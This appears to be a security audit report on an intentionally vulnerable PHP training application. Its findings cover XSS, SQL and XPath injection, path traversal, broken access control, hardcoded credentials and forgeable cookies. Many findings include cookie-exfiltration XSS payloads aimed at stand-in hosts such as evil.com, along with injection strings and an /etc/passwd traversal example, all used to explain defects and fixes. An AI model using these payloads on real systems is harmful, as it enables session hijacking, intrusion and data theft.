
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
...
$this->htmlContent .= $string;
```
- **Explanation**: Both `$_POST['user']` (interpolated directly) and `$_POST['resource']` (assigned from user input at line 69) are embedded into an HTML string and appended to `$this->htmlContent` without any HTML-escaping. An attacker submits e.g. `resource = <script>document.location='https://evil.test/?c='+document.cookie</script>` and the payload is rendered in the page of anyone viewing the result, enabling session hijacking, phishing, or client-side attacks. `htmlspecialchars()` (or equivalent templating escape) must be applied to both values before output.

### [HIGH] Broken access control: user identity accepted from request, enabling impersonation
- **File**: `challenges/single/AccessControlMatrix/index.php:67-68`
- **CWE**: CWE-285
- **Evidence**:
```php
if (isset($_POST['user'])) {
    $userId = $this->getUserId($_POST['user']);
    $resource = $_POST['resource'];
    $userRole = \jf::$RBAC->Users->AllRoles($userId);
    $userRoleTitle = $userRole[0]['Title'];

    $string = "<h4>User $_POST[user] [".
        $userRoleTitle."] requested Resource $resource : ";

    if (\jf::Check($resource, $userId)) {
```
- **Explanation**: The user ID used for the authorization decision (`\jf::Check($resource, $userId)`) is derived entirely from a client-supplied `user` parameter rather than from the authenticated session. An attacker can submit any username (e.g. `Mark`, the admin holding the `account_manager` permission) and the application performs the permission check and reveals the result ("Access Granted/Denied") as that user, including the victim's role title (line 71 leaks it in the output). This is an authentication/authorization binding flaw: authorization decisions and role information are exposed for arbitrary accounts, allowing privilege enumeration and unauthorized actions performed under another user's identity. The identity must come from the server-side session, never from a request parameter.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing authorization check on Delete action allows any authenticated user to delete arbitrary users
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-104`
- **CWE**: CWE-862
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The server-side handler for the `Delete` action never verifies that the logged-in user has the `admin` role. The role is fetched only to mark the lesson as completed, and `deleteUser()` is executed unconditionally as long as the target is not the logged-in user. The UI (lines 168–198) hides the "Delete" button for `employee`/`manager` roles, but this client-side restriction is trivially bypassed by submitting `action=Delete&user=<id>` directly (e.g., with curl or by tampering the form in the browser). Any logged-in employee can therefore delete any user record, including admins, causing permanent data loss and denial of the admin's functionality. This is the classic business-layer access control flaw where authorization is enforced only in the presentation layer.

### [HIGH] Unauthenticated IDOR in View action exposes sensitive PII including credit card numbers
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89` (and `:202-244`)
- **CWE**: CWE-639
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
}
...
private function showScreen3()
{
    $userDetails = $this->getUsers($_POST['user']);
```
- **Explanation**: The `View` handler never checks that a user is logged in (`getSessionData(self::SESSION_NAME)` is never consulted) nor that the requested `$_POST['user']` matches the logged-in identity or is permitted by the user's role. An unauthenticated attacker can simply send `POST action=View&user=<any id>` and retrieve any record's full details, which `showScreen3()` renders directly: name, address, phone, salary, credit card number (`cc_no`) and card limit. This is both a missing authentication check and an insecure direct object reference over sensitive financial data, enabling mass harvesting of all users' PII by iterating over ids 1–7.

### [LOW] Plaintext password storage and weak seed credentials
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265` (and `:305-322`)
- **CWE**: CWE-256
- **Evidence**:
```
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
...
'(role, first_name, last_name, password, street, city, phone, salary, cc_no, cc_limit) values
('employee', 'Larry', 'Stooge', 'larry', ...
```
- **Explanation**: Passwords are stored in cleartext in the database (schema at lines 300–303 declares `password varchar(50)` with no hashing, and seed data inserts them as plain strings such as `'larry'`, `'admin'` user `'john'`). Anyone with database read access (SQL injection elsewhere, backup leak, log exposure) obtains valid credentials for every account, including the `admin` account. Passwords should be stored with a salted adaptive hash (bcrypt/Argon2). Additionally, `validateLogin()` performs a non-constant-time string comparison via the SQL `=` operator, which is a minor secondary weakness.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication on exception (broken authentication)
- **File**: `challenges/single/FailOpenAuthentication/index.php:78-91`
- **CWE**: CWE-288 (Authentication Bypass Using Alternate Path)
- **Evidence**:
```
                try {
                    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
                        // Login successful using valid credentials
                        // Do nothing
                    } else {
                        // Login not successful. Delete the session, show the message
                        $this->deleteSessionData(self::SESSION_NAME);
                        $this->addErrorMessage("Invalid username or password");
                    }
                } catch (\Exception $e) {
                    // Because of the exception session
                    // is not deleted and Login in successful
                    $this->setCompleted(true);
                }
```
- **Explanation**: The session data (`login`) is persisted at line 76 *before* credentials are validated, and is only deleted on the explicit failure path. If any exception is thrown inside the `try` block (e.g., by manipulating the authentication parameters — omitting the `password` key or supplying unexpected types/lengths, as the hints themselves suggest), the `catch` handler swallows the error and never deletes the session. Execution then reaches line 99, where `getSessionData(self::SESSION_NAME)` returns the unauthenticated attacker-supplied username, granting a logged-in session without any valid credentials. An attacker bypasses authentication entirely by forcing an error during the check.

### [MEDIUM] Reflected/Stored XSS via unescaped username in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79 (Cross-site Scripting)
- **Evidence**:
```
        $this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: `$username` originates directly from user input (`$this->saveSessionData(self::SESSION_NAME, $_POST['username'])` at line 76, later returned by `getSessionData` at line 99 and passed to `showWelcomeMessage()`). It is interpolated into the HTML response without `htmlspecialchars()` or any output encoding. An attacker submits a username such as `<script>document.location='//evil.com/?c='+document.cookie</script>`; once the session persists (trivially achieved via the fail-open path above, or any successful login), the payload executes in the browser of anyone viewing the authenticated page, enabling session theft/defacement.

### [LOW] Hardcoded plaintext credentials
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
    const USERNAME = "webgoat";
    const PASSWORD = "webgoat";
```
- **Explanation**: Valid credentials are hardcoded in plaintext in the source. Anyone with access to the source (or the shipped distribution) can log in with `webgoat`/`webgoat` without guessing. Credentials should be stored outside the codebase and verified via a salted password hash (e.g., `password_hash()`/`password_verify()`), not compared as plaintext constants.

## challenges/single/ForcedBrowsing/index.php

### [HIGH] Broken Access Control — Unauthenticated Forced Browsing to Configuration Page
- **File**: `challenges/single/ForcedBrowsing/index.php:64-67`
- **CWE**: CWE-425 (Direct Request ('Forced Browsing'))
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The request route is checked against the pattern `#/conf$#` with no authentication or authorization check of any kind (no session check, no role check, no token). Any unauthenticated user who requests a URL ending in `/conf` (e.g., by guessing the URL, as the hints themselves confirm: "The config page is guessable and hackable") directly reaches the administrative configuration page via `showConfig()`, which grants access to the admin password-reset functionality ("Welcome to the configuration page. You can reset the admin password"). An attacker can exploit this simply by appending `/conf` to the lesson URL, bypassing the intended access flow entirely — the classic forced-browsing / direct-request attack. Impact: unauthorized access to administrative functionality and disclosure of the existence and location of the admin password-reset capability. Additionally, using the broad superglobal `$_REQUEST` (line 64) means the check can be satisfied via GET, POST, or COOKIE parameters, further easing exploitation.

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Hardcoded credential in source code
- **File**: `challenges/single/ForgotPassword/index.php:34`
- **CWE**: CWE-798
- **Evidence**:
```php
    const USERNAME = "admin";
    const FAV_COLOR = "green";
    const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The "recovered" password is stored as a plaintext constant directly in the source code. Anyone with read access to the repository/source (e.g., via a public code host, a source disclosure bug elsewhere in the application, or version-control history) learns the credential without ever solving the intended challenge. If this password is reused for a real account or shared across lessons/deployments, it grants unauthorized access. Secrets should never be hardcoded; they should be retrieved at runtime from a secure secret store, and ideally the answer should be verified via a one-way hash rather than stored in recoverable form.

Note on other findings: the interpolation of `$_POST[username]` into HTML at line 81 is **not** exploitable as reflected XSS, because that code path is only reachable when `$_POST['username']` strictly equals the constant `"admin"`, so the interpolated value is never attacker-controlled. The lack of lockout/rate limiting on the color guess is intentional to the lesson design and the secret space is not exposed through this file alone, so neither is reported as a standalone defect here.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Cookie set without HttpOnly flag enables theft via XSS
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u`, which mimics a session cookie holding a session identifier (`SESSION-123456678`), is set with the `$httponly` parameter explicitly set to `false`. If any XSS vulnerability exists in the application (this lesson is categorized under "Cross-Site Scripting (XSS)"), an attacker can inject JavaScript such as `document.cookie` to exfiltrate the session identifier, enabling session hijacking. The same cookie is also set without the `Secure` flag, so it would be transmitted over plain HTTP.

### [LOW] Client-controlled parameter marks lesson as completed
- **File**: `challenges/single/HTTPOnly/index.php:81`
- **CWE**: CWE-804 (Guessable CAPTCHA) / Broken Access Control — client-side trust
- **Evidence**:
```
if (isset($_POST['success'])) {
     $this->setCompleted(true);
}
```
- **Explanation**: Completion of the lesson is granted solely based on an attacker-controlled POST parameter with no server-side verification that the lesson objective was actually achieved. Any user can directly send `POST ...?success=1` (or a form field `success=anything`) to bypass the lesson logic entirely and have the progress recorded as complete. Impact is limited in this training context, but it demonstrates a server trusting client-supplied state for an authorization/progress decision.

## challenges/single/HiddenFields/index.php

### [MEDIUM] Client-side price tampering (hidden field trusted by server)
- **File**: `challenges/single/HiddenFields/index.php:65-70`
- **CWE**: CWE-602
- **Evidence**:
```php
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The server computes the charge using `$_POST['price']`, a value that originates from a hidden form field controlled entirely by the client. An attacker can intercept the request (or edit the form) and supply an arbitrary price/quantity, causing the server to bill any amount the attacker chooses. Here the "purchase" succeeds (lesson marked complete) whenever the attacker submits a price below 3000, demonstrating that security-relevant business decisions are based on client-supplied data instead of a server-side source of truth (e.g., a price looked up from a catalog by product ID). This is the classic hidden-field parameter tampering flaw exploited in e-commerce checkout flows.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unescaped user input rendered into HTML
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The user-supplied `$_POST['username']` value is reflected directly into the lesson's HTML output (`$this->htmlContent`) without any output encoding such as `htmlspecialchars()`. The only transformation applied is `str_replace("\n", "<br>", ...)`, which actually converts input into raw HTML markup, further confirming that user input is interpolated as HTML. An attacker can submit a username such as `<script>document.location='//evil.example/?c='+document.cookie</script>` (URL-encoded in the POST body) and any user viewing the page with the attacker-crafted link will execute the injected script in the context of the application origin, enabling cookie/session theft, credential harvesting, or defacement. Since the lesson is designed to accept CRLF characters (`%0d%0a`), an attacker can trivially craft payloads that also break the surrounding markup, guaranteeing script execution.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated user input
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: `getWeatherInfo()` is called at line 106 with the raw, user-controlled value `$_POST['station']`, which is concatenated directly into the SQL query without parameterization, casting, or escaping. An attacker can submit a crafted `station` value (e.g., `101 OR 1 = 1`, or worse, `0 UNION SELECT ...` depending on the DB backend behind `\jf::SQL`) to alter the query logic and dump arbitrary rows from the table. Depending on the underlying database layer and its privileges, stacked queries or UNION-based extraction of other database data may also be possible. Impact: full read access to the application database content as the DB user, and lesson-completion bypass. The query should use a bound placeholder (e.g., `"WHERE station = ?"` with the id as a parameter).

### [MEDIUM] Reflected XSS via unescaped POST parameter in HTML output
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw user-supplied `$_POST['station']` value is echoed back into the HTML response without `htmlspecialchars()` or any output encoding. An attacker who can get a victim to submit a crafted POST request (e.g., via an auto-submitting cross-domain form, since this endpoint apparently accepts regular form POSTs) can inject arbitrary HTML/JavaScript, e.g. `station=<script>document.location='//evil/?c='+document.cookie</script>`, which executes in the context of the application's origin, enabling cookie theft, session hijacking, or defacement. Additionally, database values rendered at lines 109–116 (`$result[station]`, `$result[name]`, etc.) are interpolated unencoded, so any data stored in the table (including via the injection above) becomes a stored-XSS vector.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal / Arbitrary File Read via POST parameter
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly onto the allowed directory with no validation or canonicalization (no `realpath()` check, no basename(), no whitelist). An attacker can bypass the intended directory restriction by submitting `file=../../../../etc/passwd` (or a Windows equivalent) via the POST body. Since the file's contents are returned with `file_get_contents()` and rendered to the user, this allows arbitrary file disclosure on the server, e.g. reading configuration files, `/etc/passwd`, or other application source code containing secrets. Note that even the lesson's own completion check at line 95 (`strpos($fileName, "/") != false`) confirms traversal with `/` is an expected attack vector, but no defense is actually implemented. Additionally, `strpos(...) != false` evaluates as false when the path starts with `/` at position 0 (e.g., `/etc/passwd`), so absolute-path reads would not even be flagged — though the file read itself happens regardless.

### [MEDIUM] Reflected XSS via unsanitized file parameter
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The user-controlled `$_POST['file']` value is echoed directly into the HTML output without `htmlspecialchars()` (or equivalent) encoding. An attacker can craft a POST request with `file=<script>document.location='https://evil.example/?c='+document.cookie</script>`; when a victim is induced to submit this form (or an attacker-controlled page auto-submits it), the injected script executes in the context of the application, enabling session hijacking, cookie theft, or actions performed as the victim. The same unescaped value is also interpolated into the `<option>` element at line 77 (`"<option value='$file'>$file</option>"`), though those values currently come from `scandir()`.

## challenges/single/SessionFixation/index.php

### [HIGH] Stored XSS via unescaped user-supplied email content
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```
        $this->htmlContent .= $emailContent;
```
```
                $this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
```
- **Explanation**: At line 79 the raw attacker-controlled `$_POST['content']` is stored in the session, and at line 148 it is appended directly to `$this->htmlContent` without any HTML encoding. An attacker submits `<script>document.location='http://evil/?c='+document.cookie</script>` (optionally wrapped with a benign `?SID=` string to pass the `strpos()` check on line 76) as the "email" content. The payload is then rendered in every subsequent page load of stage 2 for that session, executing arbitrary JavaScript in the victim's browser (session hijacking, credential theft, defacement). The payload persists in the session, making this a stored XSS rather than purely reflected.

### [LOW] Hardcoded plaintext credentials
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME = "Jane";
    const PASSWORD = "tarzan";
```
- **Explanation**: The login check at line 89 compares submitted credentials against plaintext constants baked into the source. Anyone with access to the source (e.g., via a repository leak, directory listing, or LFI elsewhere) learns valid credentials ("jane" / "tarzan"). Credentials should never be hardcoded; use a properly hashed, salted credential store. While this is intentional for the lesson, in any real deployment this pattern would expose the account.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Weak obfuscated authentication cookie allows forgery (broken crypto)
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:91-99`
- **CWE**: CWE-327
- **Evidence**:
```
            if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
                $this->showWelcomeMessage(self::USERNAME1);
            } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME2.self::SALT)) {
                $this->showWelcomeMessage(self::USERNAME2);
            } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME3.self::SALT)) {
```
```
    private function encode($string)
    {
        for ($i = 0; $i < strlen($string); $i++) {
            $string[$i] = chr(ord($string[$i]) + 1);
        }

        return strrev($string);
    }
```
- **Explanation**: Session authentication relies entirely on a cookie value produced by a trivially reversible transformation — a Caesar shift of +1 per character followed by a string reversal — combined with a hardcoded, constant salt (`"12345"`, line 35). There is no server-side session state: any client presenting the "encoded" cookie is fully authenticated. An attacker can trivially compute the valid cookie for any account offline, e.g. for `alice` the cookie is `strrev` of each character of `"alice12345"` incremented by one (`"fefdmbN56"`), then set that cookie and gain access as that user, bypassing authentication entirely. Even without knowing the algorithm, the cookie is guessable from its structure. A cryptographically signed/HMAC'd token or server-side session IDs should be used instead.

### [HIGH] Hardcoded credentials and secret salt
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:31-35`
- **CWE**: CWE-798
- **Evidence**:
```
    const AUTH_COOKIE = "AuthCookie";
    const USERNAME1 = "webgoat";
    const USERNAME2 = "owasp";
    const USERNAME3 = "alice";
    const SALT = "12345";
```
```
        if ($_POST['username'] == self::USERNAME1 && $_POST['password'] == self::USERNAME1) {
```
- **Explanation**: Valid usernames and passwords are hardcoded as source constants, and each user's password is simply their username (`webgoat`/`webgoat`, `owasp`/`owasp`). Anyone with access to the source (or a leaked build) obtains valid credentials for every account, and the shared `SALT` constant used in cookie derivation is also exposed, making the cookie forgery in the previous finding fully deterministic. Additionally, the third account (`alice`) has no login path but is accepted via a forged cookie, so credentials cannot be rotated for it. Credentials and secrets must be stored outside the code (e.g., in a secrets store) and passwords must be individually salted and hashed.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in authentication query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643 (Improper Neutralization of Data within XPath Expressions)
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied `$_POST['username']` and `$_POST['pass']` are concatenated directly into an XPath query without any sanitization or parameterization. An attacker can submit a payload such as `username = ' or '1'='1` and `pass = ' or '1'='1` (or simply `username = ' or 1=1 or ''='`), which alters the predicate to always evaluate true. This bypasses the credential check entirely, returns every employee record, and since the code sets `$this->setCompleted(true)` when `count($employees) > 1`, the attacker also triggers the success condition of the authentication check. Impact: complete authentication bypass and unauthorized disclosure of all employee data (login IDs, account numbers, salaries) stored in `employees.xml`. While this code is intentionally vulnerable as a training lesson, it is a genuine, exploitable injection flaw as written; it should use an XPath parameterized query (e.g., `XPathObject->query()` with `XPathParameter`) or strict input validation.

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unsanitized `$_POST['pin']` echoed into HTML
- **File**: `challenges/single/XSS1/index.php:71-72`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `pin` parameter is interpolated directly into an HTML response without any output encoding (`htmlspecialchars`) or validation on failure. Although the `is_numeric()` check fails for non-numeric input, the failing input is still echoed back verbatim, so an attacker can submit a `pin` value such as `"><script>document.location='https://evil.tld/?c='+document.cookie</script>` (via a crafted auto-submitting form or POST request) and have arbitrary JavaScript execute in the context of the application's origin. Impact includes session/cookie theft (the lesson hints specifically reference disclosing the JSESSIONID cookie), credential capture, and performing actions as the victim user.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS)
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
...
foreach ($allMessages as $message) {
    $this->htmlContent .= "<li>$message[message]</li>";
}
```
- **Explanation**: User-supplied input from `$_POST['message']` is stored in the database via `addMessage()` (line 65/111) and later rendered into the HTML page (line 78) without any output encoding or sanitization (`htmlspecialchars`, template escaping, etc.). An attacker can submit a payload such as `<script>document.location='http://evil.com/?c='+document.cookie</script>` as a message; the payload is persisted (stored XSS) and executes in the browser of every user who views the lesson page, allowing session hijacking, cookie theft, credential capture, or defacement. Even though this is an intentional training exercise, as deployed it is a genuine stored XSS sink: the value flows from `$_POST` → database → HTML with no sanitization at either the input or output stage.

### [MEDIUM] Client-Controlled Completion Flag (Broken Access Control on Lesson State)
- **File**: `challenges/single/XSS2/index.php:68-71`
- **CWE**: CWE-807 (Reliance on Untrusted Inputs in a Security Decision)
- **Evidence**:
```php
if (isset($_POST['success'])) {     // If the submission is correct
    $this->setCompleted(true);
    $this->deleteMessages();
}
```
- **Explanation**: The decision that the lesson challenge was "correctly solved" is made solely on the presence of a client-supplied POST parameter (`success`), with no server-side validation that the XSS challenge was actually performed. Any user (or an attacker forging requests on behalf of a victim, e.g., via CSRF, since no token verification is present) can send `POST ... success=1` to mark the lesson/progress state as completed. If lesson completion feeds into a grading, certification, or privilege model, this allows state manipulation without performing the required action, and the accompanying unauthenticated `deleteMessages()` call lets an attacker wipe other users' stored messages via a single forged request.

## challenges/single/XSS3/index.php

### [HIGH] Reflected/Stored Cross-Site Scripting (XSS) via unsanitized POST input
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The user-supplied `$_POST['message']` value is passed directly to `addMessage()` with no input validation or output encoding (no `htmlspecialchars()` or equivalent). Any message submitted by an attacker is rendered back into the lesson's HTML page (assembled via `content.html` and the message list), so arbitrary JavaScript/HTML injected through the `message` parameter executes in the browser of any user who views the page. Since the message persists and is shown to other users of the application, this is effectively a stored XSS: an attacker can steal session cookies, hijack sessions, or perform actions on behalf of victims. Even though this file is part of an intentionally vulnerable training lesson, within the running application the flaw is directly exploitable via a POST request such as `submit=1&message=<script>document.location='//evil/?c='+document.cookie</script>`.
